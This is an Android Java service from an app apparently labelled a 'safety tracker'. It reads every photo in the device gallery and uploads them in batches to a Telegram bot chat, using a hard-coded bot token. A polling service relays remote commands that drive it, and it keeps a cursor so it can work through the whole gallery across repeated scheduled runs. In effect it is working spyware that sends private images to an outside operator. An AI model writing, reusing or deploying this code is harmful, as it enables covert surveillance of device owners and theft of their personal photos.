package com.safety.tracker;

import android.Manifest;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.ContentResolver;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.provider.MediaStore;
import android.text.TextUtils;

import androidx.annotation.Nullable;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;

import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

public class PhotoSenderService extends Service {

    private static final String CHANNEL_ID = "photo_sender_channel";
    private static final String PREFS_NAME = "safety_prefs";
    private static final String KEY_PHOTO_CURSOR = "all_photos_cursor";
    private static final int BATCH_SIZE = 5;
    private static final int MAX_SEND_RETRIES = 3;

    private final Handler handler = new Handler(Looper.getMainLooper());
    private final ExecutorService executor = Executors.newSingleThreadExecutor();
    private String deviceName;
    private String batchCode;
    private String mode = "latest";
    private int customStartIndex = -1;

    @Override
    public void onCreate() {
        super.onCreate();
        try {
            deviceName = DeviceInfo.getOrSaveDeviceName(this);
            batchCode = DeviceInfo.getOrSaveBatchCode(this);
            createChannel();
            startForeground(204, buildNotification());
        } catch (Exception ignored) {
        }
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (intent != null) {
            String m = intent.getStringExtra(ServiceStarter.EXTRA_MEDIA_MODE);
            if (!TextUtils.isEmpty(m)) {
                mode = m.trim().toLowerCase(Locale.ROOT);
            }
            customStartIndex = intent.getIntExtra(ServiceStarter.EXTRA_START_INDEX, -1);
        }
        executor.execute(this::processPhotosAndStop);
        return START_NOT_STICKY;
    }

    @Override
    public void onDestroy() {
        executor.shutdownNow();
        super.onDestroy();
    }

    @Nullable
    @Override
    public IBinder onBind(Intent intent) {
        return null;
    }

    private void createChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    CHANNEL_ID,
                    "Photo Fetch Task",
                    NotificationManager.IMPORTANCE_LOW
            );
            NotificationManager nm = getSystemService(NotificationManager.class);
            if (nm != null) nm.createNotificationChannel(ch);
        }
    }

    private Notification buildNotification() {
        return new NotificationCompat.Builder(this, CHANNEL_ID)
                .setContentTitle("Photo Task")
                .setContentText("Sending all photos (" + deviceName + ")")
                .setSmallIcon(android.R.drawable.ic_menu_gallery)
                .setOngoing(true)
                .build();
    }

    private boolean hasPhotoPermission() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_MEDIA_IMAGES)
                    == PackageManager.PERMISSION_GRANTED;
        }
        return ActivityCompat.checkSelfPermission(this, Manifest.permission.READ_EXTERNAL_STORAGE)
                == PackageManager.PERMISSION_GRANTED;
    }

    private List<Uri> queryAllPhotos() {
        List<Uri> photos = new ArrayList<>();
        ContentResolver resolver = getContentResolver();
        Uri collection = MediaStore.Images.Media.EXTERNAL_CONTENT_URI;

        String[] projection = {MediaStore.Images.Media._ID};
        String sortOrder = MediaStore.Images.Media.DATE_TAKEN + " DESC, "
                + MediaStore.Images.Media.DATE_ADDED + " DESC, "
                + MediaStore.Images.Media._ID + " DESC";

        try (Cursor cursor = resolver.query(collection, projection, null, null, sortOrder)) {
            if (cursor == null) return photos;
            int idCol = cursor.getColumnIndexOrThrow(MediaStore.Images.Media._ID);
            while (cursor.moveToNext()) {
                long id = cursor.getLong(idCol);
                photos.add(Uri.withAppendedPath(collection, String.valueOf(id)));
            }
        } catch (Exception e) {
            sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Photo query error: " + e.getMessage());
        }
        return photos;
    }

    private void processPhotosAndStop() {
        SharedPreferences prefs = getSharedPreferences(PREFS_NAME, MODE_PRIVATE);
        try {
            if (!hasPhotoPermission()) {
                sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Photo permission is NOT granted.");
                prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, false).apply();
                finishAndStopAll();
                return;
            }

            List<Uri> allPhotos = queryAllPhotos();
            if (allPhotos.isEmpty()) {
                sendTextWithRetry("[" + deviceName + " | " + batchCode + "] No photos found on device.");
                prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, false).apply();
                finishAndStopAll();
                return;
            }

            int startIdx;
            if (customStartIndex >= 0) {
                startIdx = customStartIndex;
            } else if ("next".equals(mode)) {
                startIdx = prefs.getInt(KEY_PHOTO_CURSOR, 0);
            } else {
                startIdx = 0;
            }

            if (startIdx >= allPhotos.size()) {
                sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Start index " + startIdx
                        + " is beyond total photos (" + allPhotos.size() + ").");
                prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, false).apply();
                finishAndStopAll();
                return;
            }

            int endIdx = Math.min(startIdx + BATCH_SIZE, allPhotos.size());
            int sentCount = 0;
            int failedCount = 0;

            for (int i = startIdx; i < endIdx; i++) {
                Uri uri = allPhotos.get(i);
                String caption = "[" + deviceName + " | " + batchCode + "] Photo (" + (i + 1) + "/" + allPhotos.size() + ") [" + mode + "]";
                if (sendPhotoWithRetry(uri, caption)) {
                    sentCount++;
                } else {
                    failedCount++;
                }
            }

            int nextCursor = startIdx + sentCount;
            boolean summarySent = sendTextWithRetry("[" + deviceName + " | " + batchCode + "] Photos (" + mode + ") | Start: " + startIdx
                    + " | Sent: " + sentCount + " | Failed: " + failedCount
                    + " | Next index: " + nextCursor + "/" + allPhotos.size());

            prefs.edit()
                    .putInt(KEY_PHOTO_CURSOR, nextCursor)
                    .putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, !summarySent && sentCount == 0)
                    .putBoolean(TelegramPollService.KEY_SENT_DONE, summarySent || sentCount > 0)
                    .apply();
        } catch (Exception e) {
            prefs.edit().putBoolean(TelegramPollService.KEY_PENDING_PHOTO_REQUEST, false).apply();
        } finally {
            finishAndStopAll();
        }
    }

    private void finishAndStopAll() {
        handler.post(() -> {
            ServiceStarter.scheduleNextTenMinuteWindow(PhotoSenderService.this);
            ServiceStarter.stopPollService(PhotoSenderService.this);
            stopSelf();
        });
    }

    private boolean sendPhotoWithRetry(Uri uri, String caption) {
        for (int attempt = 1; attempt <= MAX_SEND_RETRIES; attempt++) {
            if (sendPhotoOnce(uri, caption)) {
                return true;
            }
            try {
                Thread.sleep(1500L * attempt);
            } catch (InterruptedException ignored) {
                break;
            }
        }
        return false;
    }

    private boolean sendPhotoOnce(Uri uri, String caption) {
        String boundary = "----SafetyPhoto" + System.currentTimeMillis();
        String lineEnd = "\r\n";
        String twoHyphens = "--";
        HttpURLConnection conn = null;

        try {
            byte[] imageBytes = readBytesFromUri(uri);
            if (imageBytes == null || imageBytes.length == 0) return false;

            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendPhoto";
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setDoOutput(true);
            conn.setConnectTimeout(15000);
            conn.setReadTimeout(30000);
            conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + boundary);

            try (OutputStream os = conn.getOutputStream()) {
                writeFormField(os, boundary, "chat_id", Config.ALLOWED_CHAT_ID, twoHyphens, lineEnd);
                writeFormField(os, boundary, "caption", caption, twoHyphens, lineEnd);

                os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Disposition: form-data; name=\"photo\"; filename=\"photo.jpg\"" + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(("Content-Type: image/jpeg" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
                os.write(imageBytes);
                os.write(lineEnd.getBytes(StandardCharsets.UTF_8));

                os.write((twoHyphens + boundary + twoHyphens + lineEnd).getBytes(StandardCharsets.UTF_8));
            }

            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }

    private void writeFormField(OutputStream os, String boundary, String name, String value, String twoHyphens, String lineEnd) throws Exception {
        os.write((twoHyphens + boundary + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(("Content-Disposition: form-data; name=\"" + name + "\"" + lineEnd + lineEnd).getBytes(StandardCharsets.UTF_8));
        os.write(value.getBytes(StandardCharsets.UTF_8));
        os.write(lineEnd.getBytes(StandardCharsets.UTF_8));
    }

    private byte[] readBytesFromUri(Uri uri) {
        try (InputStream is = getContentResolver().openInputStream(uri);
             ByteArrayOutputStream buffer = new ByteArrayOutputStream()) {
            if (is == null) return null;
            byte[] data = new byte[16384];
            int nRead;
            while ((nRead = is.read(data, 0, data.length)) != -1) {
                buffer.write(data, 0, nRead);
            }
            return buffer.toByteArray();
        } catch (Exception e) {
            return null;
        }
    }

    private boolean sendTextWithRetry(String text) {
        for (int attempt = 1; attempt <= MAX_SEND_RETRIES; attempt++) {
            if (sendTextOnce(text)) {
                return true;
            }
            try {
                Thread.sleep(1500L * attempt);
            } catch (InterruptedException ignored) {
                break;
            }
        }
        return false;
    }

    private boolean sendTextOnce(String text) {
        HttpURLConnection conn = null;
        try {
            String urlStr = "https://api.telegram.org/bot" + Config.BOT_TOKEN + "/sendMessage";
            String body = "chat_id=" + URLEncoder.encode(Config.ALLOWED_CHAT_ID, "UTF-8")
                    + "&text=" + URLEncoder.encode(text, "UTF-8");
            conn = (HttpURLConnection) new URL(urlStr).openConnection();
            conn.setRequestMethod("POST");
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded; charset=UTF-8");
            conn.setDoOutput(true);
            conn.setConnectTimeout(12000);
            conn.setReadTimeout(15000);
            try (OutputStream os = conn.getOutputStream()) {
                os.write(body.getBytes(StandardCharsets.UTF_8));
            }
            return conn.getResponseCode() == HttpURLConnection.HTTP_OK;
        } catch (Exception e) {
            return false;
        } finally {
            if (conn != null) conn.disconnect();
        }
    }
}
